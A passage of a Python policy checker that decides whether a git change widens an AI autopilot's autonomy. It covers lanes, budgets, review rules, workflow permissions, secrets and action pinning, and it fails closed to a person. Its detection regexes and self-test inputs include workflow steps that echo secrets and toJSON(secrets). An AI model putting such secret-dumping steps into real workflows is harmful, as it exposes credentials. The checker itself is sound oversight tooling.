#!/usr/bin/env python3
"""Whether a change widens the organisation's autonomy (#397): a permission,
a lane or a limit.

The golden rule keeps the paths that govern autonomy (`constitution` in
policy/autonomy.yml) with a person. One exception: a reproduced bug's fix
(the `bugfix-reproduced` lane, `constitution-merge`) may merge on its own in
those paths, and only when it widens nothing. This says so, from git alone,
comparing the change's base (the merge base) with its head; never from the
review's words. Anything it cannot tell counts as widening, and so
does any other change to a protected path: a script, a rule, a review
profile, a workflow's steps are code and words whose meaning no check can
compare, so a person reads them (fails closed). Only the policies below are
data it reads whole; a reproduced bug's fix elsewhere in the constitution
is still accepted and worked by the autopilot, and a person merges it. A
person's accepted issue in the organisation's own repository (#1229) uses
it too: there only a `person-only` path counts as code or words.

What widens:
  policy/autonomy.yml, .github/autonomy.yml
    a lane added; a lane that accepted by a person accepting by policy; a
    lane switched on; a repository a lane covers added; `merge`, `ceiling`
    or `constitution-merge` raised (or added); a lane's `origin` or `type`
    changed; the autopilot switched on; more rounds, runs or budget; a
    protected path (`constitution`) or a `person-merges` label removed;
    `autopilot-mode` raised (guided < decide < full); `planned-release` set to auto; a
    security patch's limits raised or a forbidden path removed; any other
    key added or changed
  policy/review-policy.default.yml, .github/review-policy.yml
    a `high-risk` path removed; a `low-risk-eligible` or `docs-paths` path
    or a `trusted-authors` login added; `auto-merge` switched on; a larger
    `max-changed-lines-untrusted`; the issue gate changed; any other key
    changed (a release's bump, the reviewer, the ways: what it cannot rank)
  .github/workflows/*.y*ml, workflow-templates/*.y*ml
    a token permission raised in any job (its own, or the workflow's it
    falls back on; none at all is every permission), a new job or workflow
    with a permission its file did not grant before, a job (or the
    workflow's own `env`) that passes or reads a secret it did not, all of
    them through toJSON(secrets) included, a new `pull_request_target` or
    `workflow_run` trigger (the engine uses no pull_request_target, which
    caller-contract.py check refuses outright, #1043; this guard stays,
    so G7 never merges one on its own)
  any other protected path (`constitution` of the policy in force:
    ORG_AUTONOMY, default policy/autonomy.yml next to this script, made
    stricter by REPO_AUTONOMY, the repository's .github/autonomy.yml), a
    workflow's steps included
    any change: code can widen autonomy without moving any of the points
    above, and no check can read what code means; for a person's accepted
    issue (LANE human-issue or delegated, #1229) only a `person-only` path:
    the person accepted the change, the review checks it against the
    issue, and the release lane's scenarios run it before v7 moves

  no-widening.py check BASE HEAD [LANE]
                                   in a clone that has both commits: one
                                   line per widening, exit 1; nothing, exit
                                   0; exit 2 when it could not tell. LANE
                                   human-issue or delegated (#1229): a
                                   protected path that is code or words
                                   counts only when it is `person-only`;
                                   in a repository other than
                                   DiluxOne/.github (GITHUB_REPOSITORY,
                                   unnamed counts as it, #1344) no code
                                   or words count, only what widens, a
                                   line of AGENTS.md's dx:org block and,
                                   under .github/workflows/, what
                                   workflow-patch names
  no-widening.py workflow-patch BASE HEAD
                                   an autopilot's workflow patch (#1304),
                                   the files under .github/workflows/ alone:
                                   what `check` finds in a workflow, and any
                                   new trigger, and any new `uses:` not
                                   pinned to a full commit SHA (`./` is the
                                   repository's own) or of an owner no
                                   workflow at BASE uses, and any change to
                                   what a job runs (all but its names and
                                   timeout) when it holds a secret or a
                                   write permission; a file there that is
                                   not a workflow counts. One line each,
                                   exit 1; nothing, exit 0; exit 2 when it
                                   could not tell, which the engine reads as
                                   a widening
  no-widening.py --test            self-test
"""
import fnmatch
import importlib.util
import json
import os
import re
import subprocess
import sys

HERE = os.path.dirname(os.path.abspath(__file__))


def _load(name, file):
    spec = importlib.util.spec_from_file_location(name, os.path.join(HERE, file))
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


autonomy = _load("autonomy", "autonomy.py")

LEVELS = ["none", "low", "medium", "high"]
PERM = {"none": 0, "read": 1, "write": 2}
AUTONOMY = ("policy/autonomy.yml", ".github/autonomy.yml")
REVIEW = ("policy/review-policy.default.yml", ".github/review-policy.yml")
WORKFLOW = re.compile(r"^(\.github/workflows|workflow-templates)/[^/]+\.ya?ml$")
# Every scope GitHub's token has: what a job with no permissions at all may get.
ALL = "*"
def level(value):
    return LEVELS.index(value) if value in LEVELS else len(LEVELS)


def raised(base, head):
    """True when the level `head` is above `base` (an unknown one is above all)."""
    return level(head) > level(base)


def as_list(value):
    return [v for v in value if isinstance(v, (str, int))] if isinstance(value, list) else []


def autonomy_widens(base, head, where):
    base, head = base if isinstance(base, dict) else {}, head if isinstance(head, dict) else {}
    out = []
    say = lambda what: out.append(f"{where}: {what}")
    known = {"autopilot", "autopilot-rounds", "autopilot-queue-rounds", "autopilot-runs", "budgets-usd", "split", "autopilot-capacity", "constitution", "person-only", "person-merges",
             "autopilot-mode", "planned-release", "security-patch", "lanes", "token-switch-minutes"}
    if head.get("autopilot") is True and base.get("autopilot") is not True:
        say("the autopilot switched on")
    for key in ("autopilot-rounds", "autopilot-queue-rounds", "autopilot-runs"):
        if key in head and (key not in base or not isinstance(head[key], int) or head[key] > base.get(key, 0)):
            if head.get(key) != base.get(key):
                say(f"{key} raised")
    hb, bb = head.get("budgets-usd") or {}, base.get("budgets-usd") or {}
    for key, value in (hb.items() if isinstance(hb, dict) else []):
        if key not in bb or not isinstance(value, (int, float)) or value > bb[key]:
            if value != bb.get(key):
                say(f"budgets-usd.{key} raised")
    # #1357: a split's limits; raising any of them widens.
    hsp, bsp = head.get("split") or {}, base.get("split") or {}
    for key, value in (hsp.items() if isinstance(hsp, dict) else []):
        if key not in bsp or not isinstance(value, (int, float)) or value > bsp[key]:
            if value != bsp.get(key):
                say(f"split.{key} raised")
    # #1439: the runner pool's capacity; raising any value widens.
    hc, bc = head.get("autopilot-capacity") or {}, base.get("autopilot-capacity") or {}
    for key, value in (hc.items() if isinstance(hc, dict) else []):
        if key not in bc or not isinstance(value, int) or value > bc[key]:
            if value != bc.get(key):
                say(f"autopilot-capacity.{key} raised")
    for key in (bc if isinstance(bc, dict) and isinstance(hc, dict) else {}):
        if key not in hc:
            say(f"autopilot-capacity.{key} removed")
    for key in ("constitution", "person-only", "person-merges"):
        gone = [p for p in as_list(base.get(key)) if p not in as_list(head.get(key))]
        if gone:
            say(f"{key}: {', '.join(map(str, gone))} removed")
    modes = {"guided": 0, "decide": 1, "full": 2}
    hm, bm = head.get("autopilot-mode") or {}, base.get("autopilot-mode") or {}
    # `mode`: the one in force once a repository's own file chose it (merge()).
    for key in ("default", "ceiling", "mode"):
        h, b = (hm or {}).get(key), (bm or {}).get(key, "guided")
        if h is not None and modes.get(h, 3) > modes.get(b, 0):
            say(f"autopilot-mode.{key} raised to {h}")
    if head.get("planned-release", "confirm") != "confirm" and base.get("planned-release", "confirm") == "confirm":
        say("planned-release set to auto")
    hs, bs = head.get("security-patch") or {}, base.get("security-patch") or {}
    for key in ("max-files", "max-lines"):
        if hs.get(key) is not None and hs.get(key) != bs.get(key) and (not isinstance(hs.get(key), int) or bs.get(key) is None or hs[key] > bs[key]):
            say(f"security-patch.{key} raised")
    gone = [p for p in as_list(bs.get("forbidden")) if p not in as_list(hs.get("forbidden"))]
    if gone:
        say(f"security-patch.forbidden: {', '.join(gone)} removed")
    for key in sorted((set(head) | set(base)) - known, key=str):
        if head.get(key) != base.get(key):
            say(f"{key} changed")
    blanes, hlanes = base.get("lanes") or {}, head.get("lanes") or {}
    for name, lane in (hlanes.items() if isinstance(hlanes, dict) else []):
        old = blanes.get(name) if isinstance(blanes, dict) else None
        if not isinstance(old, dict):
            say(f"lanes.{name} added")
            continue
        lane = lane if isinstance(lane, dict) else {}
        if lane.get("accept") != old.get("accept") and lane.get("accept") != "human":
            say(f"lanes.{name}.accept set to {lane.get('accept')}")
        if lane.get("enabled", True) is not False and old.get("enabled", True) is False:
            say(f"lanes.{name} switched on")
        new = [r for r in as_list(lane.get("repositories")) if r not in as_list(old.get("repositories"))]
        if new:
            say(f"lanes.{name}.repositories: {', '.join(map(str, new))} added")
        for part in ("merge", "ceiling", "constitution-merge"):
            h, b = lane.get(part), old.get(part)
            if h is None:
                continue
            for key in ("max-risk", "max-complexity"):
                hv = (h or {}).get(key) if isinstance(h, dict) else "?"
                bv = (b or {}).get(key, "none") if isinstance(b, dict) else "none"
                if raised(bv, hv):
                    say(f"lanes.{name}.{part}.{key} raised to {hv}")
        for key in sorted((set(lane) | set(old)) - {"description", "evidence", "accept", "enabled", "repositories", "merge", "ceiling", "constitution-merge"}):
            if lane.get(key) != old.get(key):
                say(f"lanes.{name}.{key} changed")
    return out


def review_widens(base, head, where):
    base, head = base if isinstance(base, dict) else {}, head if isinstance(head, dict) else {}
    out = []
    gone = [p for p in as_list(base.get("high-risk")) if p not in as_list(head.get("high-risk"))]
    if gone:
        out.append(f"{where}: high-risk {', '.join(map(str, gone))} removed")
    for key in ("low-risk-eligible", "docs-paths", "trusted-authors"):
        new = [p for p in as_list(head.get(key)) if p not in as_list(base.get(key))]
        if new:
            out.append(f"{where}: {key} {', '.join(map(str, new))} added")
    if head.get("auto-merge") is True and base.get("auto-merge") is not True:
        out.append(f"{where}: auto-merge switched on")
    h, b = head.get("max-changed-lines-untrusted"), base.get("max-changed-lines-untrusted")
    if h != b and h is not None and (not isinstance(h, int) or b is None or h > b):
        out.append(f"{where}: max-changed-lines-untrusted raised")
    if head.get("issue-gate") != base.get("issue-gate"):
        out.append(f"{where}: the issue gate changed")
    # Every other key, whatever it means (a release's bump, the reviewer, the
    # ways, what is allowed on its own): a change is read as widening.
    known = {"high-risk", "low-risk-eligible", "docs-paths", "trusted-authors", "auto-merge", "max-changed-lines-untrusted", "issue-gate"}
    for key in sorted((set(head) | set(base)) - known, key=str):
        if head.get(key) != base.get(key):
            out.append(f"{where}: {key} changed")
    return out


def perms(value):
    """A permissions block as {scope: 0|1|2}; None (no block at all) is every
    scope, written."""
    if value is None:
        return {ALL: 2}
    if value == "write-all":
        return {ALL: 2}
    if value == "read-all":
        return {ALL: 1}
    if isinstance(value, dict):
        return {str(k): PERM.get(str(v), 3) for k, v in value.items()}
    return {ALL: 3}


def above(head, base):
    """The scopes `head` grants above `base`."""
    out = []
    for scope, lvl in head.items():
        have = base.get(scope, base.get(ALL, 0))
        if lvl > have:
            out.append(scope)
    return out


def secrets_of(job):
    text = json.dumps(job, sort_keys=True)
    names = set(re.findall(r"secrets\s*(?:\.\s*|\[\s*\\?['\"])([A-Za-z_][A-Za-z0-9_]*)", text))
    if re.search(r"toJSON\s*\(\s*secrets\s*\)", text, re.I):
        names.add("(every secret)")
    passed = job.get("secrets") if isinstance(job, dict) else None
    if passed == "inherit":
        names.add("(inherit)")
    elif isinstance(passed, dict):
        names |= {f"(passes {k})" for k in passed}
    return names


def triggers(wf):
    on = wf.get("on", wf.get(True)) if isinstance(wf, dict) else None
    if isinstance(on, str):
        return {on}
    if isinstance(on, list):
        return {str(x) for x in on}
    if isinstance(on, dict):
        return {str(x) for x in on}
    return set()


def workflow_widens(base, head, where):
    """base is None for a new file; head None for a removed one."""
    if head is None:
        return []
    out = []
    head = head if isinstance(head, dict) else {}
    old = base if isinstance(base, dict) else None
    for t in sorted(triggers(head) - (triggers(old) if old else set())):
        if t in ("pull_request_target", "workflow_run"):
            out.append(f"{where}: a new {t} trigger")
    hwf = head.get("permissions") if "permissions" in head else None
    bwf = (old.get("permissions") if "permissions" in old else None) if old else {}
    # The file's own grant: a new file grants nothing yet; one with no block grants every scope.
    file_grant = perms(bwf) if old is not None else {}
    if old is not None and "permissions" in head and above(perms(hwf), perms(bwf)):
        out.append(f"{where}: the workflow's permissions raised ({', '.join(above(perms(hwf), perms(bwf)))})")
    new_env = sorted(secrets_of({"env": head.get("env")}) - (secrets_of({"env": old.get("env")}) if old else set()))
    if new_env:
        out.append(f"{where}: the workflow's env reads {', '.join(new_env)}")
    bjobs = (old.get("jobs") or {}) if old else {}
    for name, job in (head.get("jobs") or {}).items():
        job = job if isinstance(job, dict) else {}
        eff = perms(job["permissions"]) if "permissions" in job else perms(hwf if "permissions" in head else None)
        prev = bjobs.get(name)
        if isinstance(prev, dict):
            beff = perms(prev["permissions"]) if "permissions" in prev else perms(bwf if old and "permissions" in old else None)
        else:
            beff = file_grant
        up = above(eff, beff)
        if up:
            out.append(f"{where}: job {name} gets {', '.join(sorted(up))} it did not have")
        new = sorted(secrets_of(job) - (secrets_of(prev) if isinstance(prev, dict) else set()))
        if new:
            out.append(f"{where}: job {name} reads or passes {', '.join(new)}")
    return out


def git(*args):
    run = subprocess.run(["git", *args], capture_output=True, text=True)
    if run.returncode != 0:
        raise RuntimeError(run.stderr.strip()[:200] or f"git {args[0]} failed")
    return run.stdout


def at(ref, path):
    """The YAML at REF:PATH as data; None when the file is not there."""
    run = subprocess.run(["git", "show", f"{ref}:{path}"], capture_output=True, text=True)
    if run.returncode != 0:
        if "does not exist" in run.stderr or "exists on disk, but not in" in run.stderr:
            return None
        raise RuntimeError(run.stderr.strip()[:200])
    return autonomy.parse_text(run.stdout)


def org_policy():
    return autonomy.load(os.environ.get("ORG_AUTONOMY") or os.path.join(HERE, "..", "policy", "autonomy.yml"))


def protected_paths():
    """The constitution in force: the organisation's, with the repository's own."""
    repo = autonomy.load(os.environ.get("REPO_AUTONOMY") or "")
    return autonomy.merge(org_policy(), repo if isinstance(repo, dict) else {}).get("constitution") or []


def repo_autonomy_widens(org, base, head, where):
    """A repository's own .github/autonomy.yml only narrows the
    organisation's: what counts is the policy in force with it, before and
    after. Taking a narrowing out (a lane it switched off, a cap it lowered,
    the whole file) widens."""
    as_repo = lambda data: data if isinstance(data, dict) else {}
    return autonomy_widens(autonomy.merge(org, as_repo(base)), autonomy.merge(org, as_repo(head)), where)


def person_only_paths():
    """What is always a person's (#1229): the organisation's `person-only`,
    with the repository's own."""
    repo = autonomy.load(os.environ.get("REPO_AUTONOMY") or "")
    return autonomy.merge(org_policy(), repo if isinstance(repo, dict) else {}).get("person-only") or list(autonomy.PERSON_ONLY_ALWAYS)


ORG_START = "<!-- dx:org:start"
ORG_END = "<!-- dx:org:end -->"


def org_block(text):
    """The organisation's block of an AGENTS.md (between its dx:org
    markers, those of scripts/agent-instructions.py), or None when TEXT
    does not hold it once."""
    if text is None or text.count(ORG_START) != 1 or text.count(ORG_END) != 1 or text.index(ORG_END) < text.index(ORG_START):
        return None
    return text[text.index(ORG_START):text.index(ORG_END) + len(ORG_END)]


def org_block_changed(base, head):
    """Whether a change from BASE to HEAD (texts, None when absent) touches
    a line of the organisation's block (#1344 Rules): its lines, or its
    markers added, removed or broken."""
    if base == head:
        return False
    return org_block(base) != org_block(head) or (org_block(head) is None and (base or "").count(ORG_START) + (head or "").count(ORG_START) > 0)


def text_at(ref, path):
    """The text at REF:PATH; None when the file is not there."""
    run = subprocess.run(["git", "show", f"{ref}:{path}"], capture_output=True, text=True)
    if run.returncode != 0:
        if "does not exist" in run.stderr or "exists on disk, but not in" in run.stderr:
            return None
        raise RuntimeError(run.stderr.strip()[:200])
    return run.stdout


def check(base, head, protected=None, person_only=None, engine=True):
    """The widenings of BASE..HEAD. PERSON_ONLY (#1229, a person's accepted
    issue): a protected path that is code or words counts only when it is
    one of these; the review and the release lane's scenarios read the rest
    of the engine's code. None (any other lane): every protected path
    counts, as before. ENGINE False (#1344, a person's accepted issue in a
    repository other than the organisation's own): only what widens
    counts (the policies; under .github/workflows/ what workflow_patch
    names: a permission, secret or trigger, a changed step in a job that
    holds a secret or a write permission, a new owner, an unpinned
    action, a file that is not a workflow), not any other code or words,
    and a change to a line of AGENTS.md's organisation's block."""
    protected = protected_paths() if protected is None else protected
    fork = git("merge-base", base, head).strip()
    # NUL-separated: a path git would quote (a tab, a quote, a non-ASCII
    # letter) is matched as it is.
    changed = [p for p in git("diff", "-z", "--name-only", "--no-renames", fork, head).split("\0") if p]
    out = []
    owners = None
    for path in changed:
        if not engine and path.startswith(WF_DIR):
            # #1344: a workflow outside the organisation's own repository is
            # read as an autopilot's workflow patch (#1304): what runs with
            # a secret or a write permission, a new owner, an unpinned
            # action. What it names, or cannot read, is a person's.
            if not WF_FILE.match(path):
                out.append(f"{path}: not a workflow file, which no check can read")
                continue
            if owners is None:
                owners = workflow_owners(fork)
            out += workflow_patch_widens(at(fork, path), at(head, path), path, owners)
            continue
        if path == ".github/autonomy.yml":
            out += repo_autonomy_widens(org_policy(), at(fork, path), at(head, path), path)
            continue
        if path in AUTONOMY:
            out += autonomy_widens(at(fork, path), at(head, path), path)
            continue
        if path in REVIEW:
            out += review_widens(at(fork, path), at(head, path), path)
            continue
        if WORKFLOW.match(path):
            out += workflow_widens(at(fork, path), at(head, path), path)
        if not engine:
            if path == "AGENTS.md" and org_block_changed(text_at(fork, path), text_at(head, path)):
                out.append(f"{path}: a line of the organisation's block (between its dx:org markers) changed")
            continue
        if any(fnmatch.fnmatch(path, p) for p in protected) and (
                person_only is None or any(fnmatch.fnmatch(path, p) for p in person_only)):
            out.append(f"{path}: a protected path that is code or words, which no check can read; a person reads what it changes")
    return out


WF_DIR = ".github/workflows/"
WF_FILE = re.compile(r"^\.github/workflows/[^/]+\.ya?ml$")
PINNED = re.compile(r"@[0-9a-f]{40}$")


def uses_of(wf):
    """Every `uses:` a workflow names: a job's (a reusable workflow) and a
    step's."""
    out = set()
    for job in ((wf.get("jobs") or {}) if isinstance(wf, dict) else {}).values():
        if not isinstance(job, dict):
            continue
        if isinstance(job.get("uses"), str):
            out.add(job["uses"].strip())
        for step in job.get("steps") or []:
            if isinstance(step, dict) and isinstance(step.get("uses"), str):
                out.add(step["uses"].strip())
    return out


def unpinned(use):
    """Whether a `uses:` runs code no commit pins: a local `./` one is the
    repository's own, a `docker://` image pinned by its digest is pinned."""
    if use.startswith("./"):
        return False
    if use.startswith("docker://"):
        return "@sha256:" not in use
    return not PINNED.search(use)


def owner(use):
    """Who a `uses:` runs the code of: a `docker://` image by its name, an
    action or a reusable workflow by its owner; a local `./` one is None,
    the repository's own."""
    if use.startswith("./"):
        return None
    if use.startswith("docker://"):
        return use.split("@", 1)[0].lower()
    return use.split("/", 1)[0].lower()


def privileged(job, wf):
    """Whether a job holds what an agent's code must not reach unread: a
    write permission (its own, or the workflow's it falls back on; none at
    all is every permission) or a secret (its own, or the workflow's env)."""
    wf = wf if isinstance(wf, dict) else {}
    eff = perms(job["permissions"]) if "permissions" in job else perms(wf["permissions"] if "permissions" in wf else None)
    return any(lvl >= 2 for lvl in eff.values()) or bool(secrets_of(job)) or bool(secrets_of({"env": wf.get("env")}))


# What a job may change without changing what it executes: the names
# people read and how long it may take. Anything else (a `run:`, a
# `uses:`, its `with:` or `env:`, an `if:`, a shell, a container, the
# workflow's env and defaults) is code, read by a person when the job holds
# a secret or a write permission.
INERT = ("name", "timeout-minutes")


def runs(job, wf):
    """What a job executes, with only INERT keys left out."""
    wf = wf if isinstance(wf, dict) else {}
    # Its permissions are not code: workflow_widens reads them.
    view = {k: v for k, v in job.items() if k not in INERT and k != "permissions"}
    view["steps"] = [{k: v for k, v in s.items() if k not in INERT} if isinstance(s, dict) else s
                     for s in (job.get("steps") or [])]
    view["(workflow)"] = {"env": wf.get("env"), "defaults": wf.get("defaults")}
    return json.dumps(view, sort_keys=True, default=str)


def workflow_patch_widens(base, head, where, owners=None):
    """What an autopilot's workflow patch widens (#1304), stricter than
    workflow_widens alone, which it reuses: any new trigger; any new `uses:`
    not pinned to a full commit SHA, or pinned but of an owner (an image)
    not in `owners`, those the repository's workflows already use (by
    default, this file's base); and any change to what a job executes when
    that job holds a secret or a write permission, a new such job
    included: the engine pushes it with a token that may write workflows,
    and a pushed branch runs it before any person reads it. base None for
    a new file, head None for a removed one."""
    if head is None:
        return []
    if not isinstance(head, dict):
        raise ValueError(f"{where}: not a workflow")
    out = workflow_widens(base, head, where)
    old = base if isinstance(base, dict) else None
    for t in sorted(triggers(head) - (triggers(old) if old else set())):
        if t not in ("pull_request_target", "workflow_run"):
            out.append(f"{where}: a new {t} trigger")
    known = set(owners) if owners is not None else {owner(u) for u in (uses_of(old) if old else set())}
    for use in sorted(uses_of(head) - (uses_of(old) if old else set())):
        if unpinned(use):
            out.append(f"{where}: {use} is not pinned to a full commit SHA")
        elif owner(use) is not None and owner(use) not in known:
            out.append(f"{where}: {use} runs the code of {owner(use)}, which no workflow here uses yet")
    bjobs = (old.get("jobs") or {}) if old else {}
    for name, job in (head.get("jobs") or {}).items():
        job = job if isinstance(job, dict) else {}
        if not privileged(job, head):
            continue
        prev = bjobs.get(name)
        if not isinstance(prev, dict):
            out.append(f"{where}: job {name} is new code that holds a secret or a write permission")
        elif runs(job, head) != runs(prev, old):
            out.append(f"{where}: job {name} changes what it runs, and holds a secret or a write permission")
    return out


def workflow_owners(ref):
    """The owners (images) the workflows at REF already use."""
    owners = set()
    for path in git("ls-tree", "-z", "-r", "--name-only", ref, "--", WF_DIR).split("\0"):
        if WF_FILE.match(path):
            wf = at(ref, path)
            owners |= {owner(u) for u in uses_of(wf)} if isinstance(wf, dict) else set()
    return owners


def workflow_patch(base, head):
    """The widenings of BASE..HEAD under .github/workflows/ alone (#1304):
    what the engine checks before it pushes an autopilot's workflow patch.
    A file there that is not a workflow is code no check can read."""
    changed = [p for p in git("diff", "-z", "--name-only", "--no-renames", base, head, "--", WF_DIR).split("\0") if p]
    owners = workflow_owners(base)
    out = []
    for path in changed:
        if not WF_FILE.match(path):
            out.append(f"{path}: not a workflow file, which no check can read")
            continue
        out += workflow_patch_widens(at(base, path), at(head, path), path, owners)
    return out


def self_test():
    failed = 0

    def ok(name, got, want):
        nonlocal failed
        if got == want:
            print(f"ok   {name}")
        else:
            print(f"FAIL {name}: got {got!r}, want {want!r}")
            failed = 1

    org = autonomy.load(os.path.join(HERE, "..", "policy", "autonomy.yml"))
    block = "# A\n\n<!-- dx:org:start -->\nNever push to main.\n<!-- dx:org:end -->\n\nThe product.\n"
    ok("#1344 dx:org: a line outside the block is not a change of it",
       org_block_changed(block, block + "More of the product.\n"), False)
    ok("#1344 dx:org: a line inside it, the block taken out or its markers broken is",
       (org_block_changed(block, block.replace("Never", "Always")), org_block_changed(block, "# A\n"),
        org_block_changed(block, block.replace("<!-- dx:org:end -->", "")), org_block_changed(None, block)), (True, True, True, True))
    ok("#1344 dx:org: an AGENTS.md with no block, before and after, has none to change",
       (org_block_changed(None, "# A\n"), org_block_changed("# A\n", "# B\n")), (False, False))
    import copy
    w = lambda change: autonomy_widens(org, change(copy.deepcopy(org)) or None, "p")

    def setter(fn):
        def go(p):
            fn(p)
            return p
        return go
    ok("the policy as it is widens nothing", autonomy_widens(org, copy.deepcopy(org), "p"), [])
    ok("a lane added widens", w(setter(lambda p: p["lanes"].__setitem__("x", {"accept": "policy"}))), ["p: lanes.x added"])
    ok("a lane's merge raised widens", w(setter(lambda p: p["lanes"]["bugfix-reproduced"]["merge"].__setitem__("max-risk", "high"))), ["p: lanes.bugfix-reproduced.merge.max-risk raised to high"])
    ok("a lane's merge lowered does not", w(setter(lambda p: p["lanes"]["bugfix-reproduced"]["merge"].__setitem__("max-risk", "low"))), [])
    ok("a ceiling added widens", w(setter(lambda p: p["lanes"]["platform"].__setitem__("ceiling", {"max-risk": "high", "max-complexity": "medium"}))),
       ["p: lanes.platform.ceiling.max-risk raised to high", "p: lanes.platform.ceiling.max-complexity raised to medium"])
    ok("a human lane accepting by policy widens", w(setter(lambda p: p["lanes"]["human-issue"].__setitem__("accept", "policy"))), ["p: lanes.human-issue.accept set to policy"])
    ok("a repository added to a lane widens", w(setter(lambda p: p["lanes"]["platform"]["repositories"].append("x"))), ["p: lanes.platform.repositories: x added"])
    ok("a lane's origin changed widens", w(setter(lambda p: p["lanes"]["platform"]["origin"]["workflows"].append("x.yml"))), ["p: lanes.platform.origin changed"])
    ok("a protected path removed widens", w(setter(lambda p: p["constitution"].remove("scripts/**"))), ["p: constitution: scripts/** removed"])
    ok("a protected path added does not", w(setter(lambda p: p["constitution"].append("x/**"))), [])
    ok("#1229 a person-only path removed widens", w(setter(lambda p: p["person-only"].remove("scripts/autonomy.py"))), ["p: person-only: scripts/autonomy.py removed"])
    ok("#1229 the person-only paths in force: the policy's", "policy/**" in person_only_paths(), True)
    ok("a person-merges label removed widens", w(setter(lambda p: p.__setitem__("person-merges", []))), ["p: person-merges: security removed"])
    ok("#1439 a higher runner cap widens, a lower one does not",
       (w(setter(lambda p: p["autopilot-capacity"].__setitem__("org", 9))), w(setter(lambda p: p["autopilot-capacity"].__setitem__("org", 4)))),
       (["p: autopilot-capacity.org raised"], []))
    ok("more budget widens", w(setter(lambda p: p["budgets-usd"].__setitem__("autopilot-work", 50))), ["p: budgets-usd.autopilot-work raised"])
    ok("more rounds widen", w(setter(lambda p: p.__setitem__("autopilot-rounds", 9))), ["p: autopilot-rounds raised"])
    ok("#1736 more rounds for the merge queue's drops widen, fewer do not",
       (w(setter(lambda p: p.__setitem__("autopilot-queue-rounds", 9))), w(setter(lambda p: p.__setitem__("autopilot-queue-rounds", 0)))),
       (["p: autopilot-queue-rounds raised"], []))
    ok("a lane switched off does not", w(setter(lambda p: p["lanes"]["platform"].__setitem__("enabled", False))), [])
    ok("a lane removed does not", w(setter(lambda p: p["lanes"].pop("platform"))), [])
    ok("a description reworded does not", w(setter(lambda p: p["lanes"]["platform"].__setitem__("description", "x"))), [])
    ok("constitution-merge raised widens", w(setter(lambda p: p["lanes"]["bugfix-reproduced"]["constitution-merge"].__setitem__("max-complexity", "high"))),
       ["p: lanes.bugfix-reproduced.constitution-merge.max-complexity raised to high"])
    ok("a new top-level key widens", w(setter(lambda p: p.__setitem__("anything", 1))), ["p: anything changed"])
    rp = {"high-risk": [".github/**"], "low-risk-eligible": ["tests/**"], "trusted-authors": ["a"], "auto-merge": False, "max-changed-lines-untrusted": 600}
    ok("the review policy: a high-risk path removed widens", review_widens(rp, {**rp, "high-risk": []}, "r"), ["r: high-risk .github/** removed"])
    ok("the review policy: a safe path or a trusted author added widens", review_widens(rp, {**rp, "low-risk-eligible": ["tests/**", "scripts/**"], "trusted-authors": ["a", "b"]}, "r"),
       ["r: low-risk-eligible scripts/** added", "r: trusted-authors b added"])
    ok("the review policy: auto-merge on widens", review_widens(rp, {**rp, "auto-merge": True}, "r"), ["r: auto-merge switched on"])
    ok("the review policy: a high-risk path added does not", review_widens(rp, {**rp, "high-risk": [".github/**", "x"]}, "r"), [])
    ok("the review policy: any other key changed widens (fails closed)",
       review_widens({**rp, "release": {"minor": "confirm"}}, {**rp, "release": {"minor": "auto"}, "auto-allowed": True}, "r"), ["r: auto-allowed changed", "r: release changed"])
    wf = {"on": {"pull_request": None}, "permissions": {"contents": "read"},
          "jobs": {"a": {"runs-on": "x", "steps": []}, "b": {"permissions": {"contents": "read", "issues": "write"}, "steps": [{"env": {"T": "${{ secrets.X }}"}}]}}}
    ok("a workflow as it is widens nothing", workflow_widens(wf, copy.deepcopy(wf), "w"), [])
    up = copy.deepcopy(wf)
    up["jobs"]["a"]["permissions"] = {"contents": "write"}
    ok("a job's permission raised widens", workflow_widens(wf, up, "w"), ["w: job a gets contents it did not have"])
    down = copy.deepcopy(wf)
    down["jobs"]["b"]["permissions"] = {"contents": "read"}
    ok("a job's permission lowered does not", workflow_widens(wf, down, "w"), [])
    new = copy.deepcopy(wf)
    del new["permissions"]
    ok("a workflow with no permissions block grants every scope: widens", workflow_widens(wf, new, "w"), ["w: job a gets * it did not have"])
    added = copy.deepcopy(wf)
    added["jobs"]["c"] = {"permissions": {"contents": "read"}, "steps": []}
    ok("a new job within the file's grant does not widen", workflow_widens(wf, added, "w"), [])
    added["jobs"]["c"]["permissions"] = {"contents": "read", "pull-requests": "write"}
    ok("a new job above the file's grant widens", workflow_widens(wf, added, "w"), ["w: job c gets pull-requests it did not have"])
    sec = copy.deepcopy(wf)
    sec["jobs"]["a"]["secrets"] = "inherit"
    ok("a job that starts passing secrets widens", workflow_widens(wf, sec, "w"), ["w: job a reads or passes (inherit)"])
    sec = copy.deepcopy(wf)
    sec["jobs"]["a"]["steps"] = [{"run": "echo ${{ secrets.Y }}"}]
    ok("a job that starts reading a secret widens", workflow_widens(wf, sec, "w"), ["w: job a reads or passes Y"])
    ok("a new workflow file with any permission widens", workflow_widens(None, wf, "w"), ["w: job a gets contents it did not have", "w: job b gets contents, issues it did not have", "w: job b reads or passes X"])
    trig = copy.deepcopy(wf)
    trig["on"]["pull_request_target"] = None
    ok("a pull_request_target trigger widens", workflow_widens(wf, trig, "w"), ["w: a new pull_request_target trigger"])
    ok("a removed workflow widens nothing", workflow_widens(wf, None, "w"), [])
    ok("PyYAML's `on: true` key is read as the triggers", triggers({True: {"push": None}}), {"push"})
    for how, step_run in (("secrets['Y']", "echo ${{ secrets['Y'] }}"), ("toJSON(secrets)", "echo '${{ toJSON(secrets) }}'")):
        sec = copy.deepcopy(wf)
        sec["jobs"]["a"]["steps"] = [{"run": step_run}]
        ok(f"a job that starts reading {how} widens", bool(workflow_widens(wf, sec, "w")), True)
    sec = copy.deepcopy(wf)
    sec["env"] = {"T": "${{ secrets.Z }}"}
    ok("the workflow's env reading a secret widens", "w: the workflow's env reads Z" in workflow_widens(wf, sec, "w"), True)

    # check() on a real repository: the merge base against the head.
    import tempfile
    with tempfile.TemporaryDirectory() as d:
        g = lambda *a: subprocess.run(["git", "-C", d, "-c", "commit.gpgsign=false", "-c", "core.hooksPath=/dev/null", "-c", "user.name=t", "-c", "user.email=t@t", *a],
                                      check=True, capture_output=True, text=True).stdout.strip()
        g("init", "-q", "-b", "main")
        os.makedirs(os.path.join(d, "policy"))
        os.makedirs(os.path.join(d, ".github", "workflows"))
        write = lambda p, t: open(os.path.join(d, p), "w").write(t)
        write("policy/autonomy.yml", "autopilot: true\nlanes:\n  a: {accept: policy, repositories: [x], merge: {max-risk: low, max-complexity: low}}\n")
